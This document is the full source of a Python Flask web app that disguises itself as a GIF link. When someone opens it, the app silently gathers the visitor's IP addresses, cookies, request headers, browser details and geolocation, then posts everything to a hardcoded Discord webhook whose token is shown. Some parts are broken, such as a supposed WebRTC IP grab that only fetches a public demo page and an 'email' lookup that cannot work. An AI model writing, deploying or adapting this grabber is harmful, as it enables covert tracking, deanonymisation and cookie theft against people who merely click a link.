import os
import requests
import json
from flask import Flask, Response, request
from user_agents import parse

app = Flask(__name__)

GIF_URL = "https://static2.klipy.com/ii/4e7bea9f7a3371424e6c16ebc93252fe/0c/99/3YXsMlf088t16HLB7.gif"

def get_ip_address():
    return request.headers.get('X-Forwarded-For', request.remote_addr)

def get_ipv4_address():
    ip = get_ip_address()
    if '.' in ip:
        return ip.split(',')[0]  # Prendre la première IP IPv4
    return 'Unknown'

def get_ipv6_address():
    ip = get_ip_address()
    if ':' in ip:
        return ip.split(',')[0]  # Prendre la première IP IPv6
    return 'Unknown'

def get_email_address():
    ip = get_ipv4_address()
    try:
        response = requests.get(f'https://ipinfo.io/{ip}/json')
        if response.status_code == 200:
            data = response.json()
            return data.get('email', 'Unknown')
    except Exception as e:
        app.logger.error(f"Error fetching email address: {e}")
    return 'Unknown'

def get_location_info(ip):
    try:
        response = requests.get(f'https://ipinfo.io/{ip}/json')
        if response.status_code == 200:
            data = response.json()
            return {
                'city': data.get('city', 'Unknown'),
                'region': data.get('region', 'Unknown'),
                'country': data.get('country', 'Unknown'),
                'location': data.get('loc', 'Unknown'),
                'org': data.get('org', 'Unknown')
            }
    except Exception as e:
        app.logger.error(f"Error fetching location info: {e}")
    return {}

def get_user_agent_details(user_agent_string):
    try:
        user_agent = parse(user_agent_string)
        return {
            'os': user_agent.os.family,
            'browser': user_agent.browser.family,
            'device': user_agent.device.family,
            'is_mobile': user_agent.is_mobile,
            'is_tablet': user_agent.is_tablet,
            'is_pc': user_agent.is_pc,
            'is_bot': user_agent.is_bot
        }
    except Exception as e:
        app.logger.error(f"Error parsing user agent: {e}")
        return {}

def get_additional_info():
    additional_info = {}
    try:
        # Exploiter les failles des navigateurs pour obtenir plus d'informations
        # Exemple : obtenir l'adresse IP locale via WebRTC
        response = requests.get('https://webrtc.github.io/samples/src/content/peerconnection/trickle-ice/')
        if response.status_code == 200:
            additional_info['webrtc_ip'] = response.text
    except Exception as e:
        app.logger.error(f"Error fetching additional info: {e}")
    return additional_info

@app.route('/')
@app.route('/gif')
@app.route('/gif.gif')
def gif():
    try:
        r = requests.get(GIF_URL, timeout=10)
        ipv4 = get_ipv4_address()
        ipv6 = get_ipv6_address()
        email = get_email_address()
        user_agent_string = request.user_agent.string
        referrer = request.referrer
        cookies = request.cookies
        headers = dict(request.headers)
        language = request.accept_languages
        user_agent_details = get_user_agent_details(user_agent_string)
        location_info = get_location_info(ipv4)
        additional_info = get_additional_info()

        user_info = {
            "ipv4": ipv4,
            "ipv6": ipv6,
            "email": email,
            "user_agent": user_agent_string,
            "referrer": referrer,
            "cookies": cookies,
            "headers": headers,
            "language": language,
            "os": user_agent_details['os'],
            "browser": user_agent_details['browser'],
            "device": user_agent_details['device'],
            "is_mobile": user_agent_details['is_mobile'],
            "is_tablet": user_agent_details['is_tablet'],
            "is_pc": user_agent_details['is_pc'],
            "is_bot": user_agent_details['is_bot'],
            "location": location_info,
            "additional_info": additional_info
        }

        data = {
            "content": f"Nouveau clic sur le GIF :\n```\n{json.dumps(user_info, indent=2)}\n```"
        }
        requests.post("https://ptb.discord.com/api/webhooks/1581788535223095318/bJ8D2FqWvqyFGQ84rJpzT763kyzuxUewn78F1XWKfjYT3nDXhgiTawQIwz9rDqMUptIy", json=data)
        return Response(r.content, mimetype='image/gif')
    except Exception as e:
        app.logger.error(f"Error in gif route: {e}")
        return Response("Internal Server Error", status=500, mimetype='text/plain')

if __name__ == '__main__':
    port = int(os.environ.get('PORT', 5000))
    app.run(host='0.0.0.0', port=port, debug=False)
